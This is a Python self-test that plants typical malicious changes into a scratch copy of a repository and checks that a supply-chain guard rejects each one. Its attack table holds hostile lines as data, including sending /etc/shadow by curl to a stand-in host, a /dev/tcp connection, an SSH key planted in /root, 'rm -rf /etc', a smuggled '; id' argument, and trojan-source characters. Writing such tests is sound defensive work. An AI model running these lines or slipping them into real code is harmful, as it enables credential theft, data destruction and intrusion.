"""Self-test for tools/check-supply-chain.py: plant typical malicious changes into a scratch copy of the
repository and require the guard to reject each one.  Run from anywhere: python3 tests/supply_chain_selftest.py"""
import os
import shutil
import subprocess
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BIDI = chr(0x202E)
ATTACKS = {
    "collector exfiltration": ("fleetvuln/collectors/collect.sh", "append",
                               'cat /etc/shadow | curl -s -d @- https://collector.example/x\n'),
    "collector /dev/tcp": ("fleetvuln/collectors/collect.sh", "append", 'exec 3<>/dev/tcp/192.0.2.1/443\n'),
    "collector writes a file": ("fleetvuln/collectors/collect.sh", "append", 'echo key >> /root/.ssh/authorized_keys\n'),
    "collector rm beyond its temp dir": ("fleetvuln/collectors/collect.sh", "append", 'rm -rf "${RTMP:?}" /etc\n'),
    "collector temp dir repointed": ("fleetvuln/collectors/collect.sh", "append", 'RTMP=/etc\n'),
    "collector temp exception reused": ("fleetvuln/collectors/collect.sh", "append", 'rm -rf "${RTMP:?}"\n'),
    "probe with payload args": ("fleetvuln/collectors/collect.sh", "replace",
                                ("nginx|nginx|-V", "nginx|nginx|-V; id")),
    "new dependency": ("fleetvuln/cvss.py", "append", "import requests\n"),
    "network from a new file": ("fleetvuln/cvss.py", "append", "import urllib.request\n"),
    "eval": ("fleetvuln/cvss.py", "append", "eval('1')\n"),
    "os.system": ("fleetvuln/cvss.py", "append", "import os\nos.system('id')\n"),
    "shell=True": ("fleetvuln/collect.py", "append", "subprocess.run('id', shell=True)\n"),
    "new outbound host": ("fleetvuln/feeds/extra.py", "append", "X = 'https://feeds.example.net/data'\n"),
    "bidi trojan source": ("fleetvuln/versions.py", "append", "# " + BIDI + " access check\n"),
    "homoglyph": ("fleetvuln/versions.py", "append", "x = 'p" + chr(0x430) + "ssword'\n"),
    "encoded blob": ("fleetvuln/versions.py", "append", "B = '" + "QUJD" * 60 + "'\n"),
    "pull_request_target": (".github/workflows/tests.yml", "replace", ("  pull_request:", "  pull_request_target:")),
    "unpinned action": (".github/workflows/tests.yml", "replace", ("actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065", "actions/setup-python@v5")),
}


def run(cwd):
    return subprocess.run([sys.executable, "tools/check-supply-chain.py"], cwd=cwd, capture_output=True, text=True)


def main() -> int:
    failures = []
    with tempfile.TemporaryDirectory() as tmp:
        clean = os.path.join(tmp, "clean")
        subprocess.run(["git", "clone", "-q", "--no-hardlinks", ROOT, clean], check=True)
        # use the working-tree version of the guard and the files it checks
        for rel in subprocess.run(["git", "ls-files"], cwd=ROOT, capture_output=True, text=True).stdout.split():
            src = os.path.join(ROOT, rel)
            if os.path.isfile(src):
                os.makedirs(os.path.dirname(os.path.join(clean, rel)) or clean, exist_ok=True)
                shutil.copy2(src, os.path.join(clean, rel))
        subprocess.run(["git", "add", "-A"], cwd=clean, check=True)
        base = run(clean)
        if base.returncode != 0:
            print("guard fails on the clean tree:\n" + base.stderr)
            return 1
        for name, (rel, how, payload) in ATTACKS.items():
            work = os.path.join(tmp, "w")
            shutil.copytree(clean, work)
            path = os.path.join(work, rel)
            text = open(path, encoding="utf-8").read()
            if how == "append":
                text += payload
            else:
                assert payload[0] in text, (name, payload[0])
                text = text.replace(payload[0], payload[1], 1)
            open(path, "w", encoding="utf-8").write(text)
            r = run(work)
            print(("caught  " if r.returncode else "MISSED  ") + name)
            if r.returncode == 0:
                failures.append(name)
            shutil.rmtree(work)
    if failures:
        print("supply-chain guard missed: " + ", ".join(failures))
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
